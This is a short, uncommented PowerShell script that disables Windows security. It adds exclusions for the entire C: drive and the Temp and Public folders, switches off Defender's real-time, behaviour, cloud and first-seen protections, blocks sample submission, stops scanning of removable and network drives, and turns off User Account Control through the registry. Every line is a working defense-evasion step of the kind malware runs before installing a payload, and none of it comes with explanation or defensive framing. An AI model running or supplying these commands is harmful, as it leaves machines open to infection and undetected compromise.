Set-MpPreference -ExclusionPath "C:\", "C:\Windows\Temp", "C:\Users\Public" -Force

Set-MpPreference -DisableRealtimeMonitoring $true -Force
Set-MpPreference -DisableIOAVProtection $true -Force
Set-MpPreference -DisableBehaviorMonitoring $true -Force
Set-MpPreference -DisableBlockAtFirstSeen $true -Force
Set-MpPreference -DisableCloudProtection $true -Force
Set-MpPreference -SubmitSamplesConsent 2

Set-MpPreference -DisableRemovableDriveScanning $true -Force
Set-MpPreference -DisableScanningMappedNetworkDrivesForFullScan $true -Force


Set-ItemProperty -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\System" -Name "EnableLUA" -Value 0 -ErrorAction SilentlyContinue